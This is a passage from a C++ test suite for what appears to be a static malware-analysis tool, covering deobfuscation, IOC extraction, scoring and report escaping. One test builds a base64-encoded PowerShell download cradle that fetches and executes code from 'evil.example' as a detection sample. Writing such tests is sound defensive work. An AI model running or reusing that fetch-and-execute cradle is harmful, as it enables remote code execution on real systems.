        out.push_back(i + 1 < in.size() ? tbl[((b & 15) << 2) | (c >> 6)] : '=');
        out.push_back(i + 2 < in.size() ? tbl[c & 63] : '=');
        i += 3;
    }
    return out;
}

static void testScriptDeobfuscation() {
    const std::string payload =
        "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/x')";
    std::string utf16;
    for (char c : payload) { utf16.push_back(c); utf16.push_back('\0'); }
    const std::string blob = b64encode(utf16);
    const std::string ps =
        "$s = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('" + blob +
        "'))\r\nInvoke-Expression $s\r\n";
    FileFacts f;
    f.type = "script";
    f.scriptLang = "powershell";
    AnalysisResult r;
    analyzeScript(reinterpret_cast<const uint8_t*>(ps.data()), ps.size(), f, Options{}, r);
    CHECK(r.script.has_value());
    CHECK(r.script->decodedLayers >= 1);
    bool decoded = false, download = false;
    for (const auto& e : r.evidence) {
        for (const auto& t : e.tags) {
            if (t == "obf:decoded") decoded = true;
            if (t == "net:download") download = true;
        }
    }
    CHECK(decoded);
    CHECK(download);

    AnalysisResult duplicate;
    const std::string duplicatePs = ps + "\r\nFromBase64String('" + blob + "')\r\n";
    analyzeScript(reinterpret_cast<const uint8_t*>(duplicatePs.data()), duplicatePs.size(), f,
                  Options{}, duplicate);
    CHECK(duplicate.script.has_value());
    if (duplicate.script) CHECK_EQ(duplicate.script->decodedLayers, 1u);

    std::string many;
    for (int i = 0; i < 105; ++i)
        many += "'" + b64encode(payload + "\r\n//" + std::to_string(i)) + "'\r\n";
    AnalysisResult capped;
    analyzeScript(reinterpret_cast<const uint8_t*>(many.data()), many.size(), f, Options{}, capped);
    CHECK(capped.script.has_value());
    if (capped.script) CHECK_EQ(capped.script->decodedLayers, 100u);
}

static void testHardeningRegressions() {
    ByteReader nullReader(nullptr, 1);
    uint8_t byte = 0;
    CHECK(!nullReader.u8(byte));
    CHECK_EQ(nullReader.remaining(), 0u);

    std::string decoded;
    CHECK(base64Decode("TQ==", decoded, 16));
    CHECK_EQ(decoded, std::string("M"));
    CHECK(!base64Decode("T=Q=", decoded, 16));
    CHECK(decoded.empty());
    CHECK(!base64Decode("AAAA", decoded, 2));
    CHECK(decoded.empty());

    AnalysisResult negative;
    addEvidence(negative, "test", "api", "negative", "", -100, Severity::Low, {});
    computeScore(negative);
    CHECK(negative.score >= 0);
    AnalysisResult large;
    for (int i = 0; i < 4; ++i)
        addEvidence(large, "test", "api", "large", "", std::numeric_limits<int>::max(),
                    Severity::High, {});
    computeScore(large);
    CHECK(large.score <= 100);
    CHECK(large.breakdown.raw >= 0);

    AnalysisResult ips;
    scanTextForIocs("1..2.3.4 1.2.3.4", "test", ips);
    bool emptyOctet = false, validIp = false;
    for (const auto& ioc : ips.iocs) {
        if (ioc.value == "1..2.3.4") emptyOctet = true;
        if (ioc.value == "1.2.3.4") validIp = true;
    }
    CHECK(!emptyOctet);
    CHECK(validIp);

    AnalysisResult limited;
    limited.opts.iocTextLimit = 7;
    const std::vector<StringRec> values = {{0, "1.2.3.4", false}, {7, "5.6.7.8", false}};
    scanStringsForIocs(values, "test", limited);
    CHECK_EQ(limited.iocs.size(), 1u);

    FileFacts pptx;
    pptx.extension = "pptx";
    const uint8_t mz[] = {'M', 'Z', 0, 0};
    classifyFile(mz, sizeof(mz), pptx);
    CHECK(pptx.extensionMismatch);
    FileFacts legacy;
    legacy.extension = "doc";
    const uint8_t pk[] = {'P', 'K', 3, 4};
    classifyFile(pk, sizeof(pk), legacy);
    CHECK_EQ(legacy.type, std::string("zip"));
    CHECK(legacy.extensionMismatch);
    CHECK(legacy.typeLabel.find("OOXML") == std::string::npos);
}

static void testReportEscaping() {
    AnalysisResult r;
    r.file.name = "[x](https://evil)";
    addEvidence(r, "test", "api", "title", "[click](https://evil)", 1, Severity::Low, {});
    const std::string md = buildMarkdownReport(r);
    CHECK(md.find("[x](https://evil)") == std::string::npos);
    CHECK(md.find("[click](https://evil)") == std::string::npos);
    CHECK(md.find("&#91;x&#93;") != std::string::npos);

    const std::string safe = consoleSafeText(std::string("bad\nname\x1B[2J"));
    CHECK(safe.find('\n') == std::string::npos);
    CHECK(safe.find('\r') == std::string::npos);
    CHECK(safe.find('\x1B') == std::string::npos);
}

static void testRuleIndependence() {
    AnalysisResult repeated;
    for (int i = 0; i < 3; ++i)
        addEvidence(repeated, "test", "anomaly", "repeat", "", 1, Severity::Low, {"anti:debug"});
    evaluateRules(repeated);
    for (const auto& hit : repeated.rules) CHECK(hit.id != "anti_analysis");

    AnalysisResult independent;
    addEvidence(independent, "test", "anomaly", "debug", "", 1, Severity::Low, {"anti:debug"});
    addEvidence(independent, "test", "anomaly", "vm", "", 1, Severity::Low, {"anti:vm"});
    addEvidence(independent, "test", "anomaly", "sandbox", "", 1, Severity::Low, {"anti:sandbox"});
    evaluateRules(independent);
    bool found = false;
    for (const auto& hit : independent.rules)
        if (hit.id == "anti_analysis") found = true;
    CHECK(found);
    const size_t ruleCount = independent.rules.size();
    const size_t evidenceCount = independent.evidence.size();
    const size_t behaviorCount = independent.behaviors.size();
    evaluateRules(independent);
    CHECK_EQ(independent.rules.size(), ruleCount);
    CHECK_EQ(independent.evidence.size(), evidenceCount);
    CHECK_EQ(independent.behaviors.size(), behaviorCount);

    AnalysisResult multiTag;
    addEvidence(multiTag, "test", "anomaly", "multi", "", 1, Severity::Low,
                {"anti:debug", "anti:vm", "anti:sandbox"});
    evaluateRules(multiTag);
    for (const auto& hit : multiTag.rules) CHECK(hit.id != "anti_analysis");
}

int main() {
    testHashes();
    testEntropy();
    testBuffer();
    testFileType();
    testStrings();
    testJson();
    testApiDb();
    testScoringAndRules();
    testIocs();
    testPeParser();
    testZipParser();
    testRar5Parser();
    testCfbMiniFatChains();
    testSecurityRegressions();
    testOvba();
    testScriptDeobfuscation();
    testHardeningRegressions();
    testReportEscaping();
    testRuleIndependence();
    std::printf("\n%d checks, %d failures\n", g_total, g_fail);
    return g_fail == 0 ? 0 : 1;
}
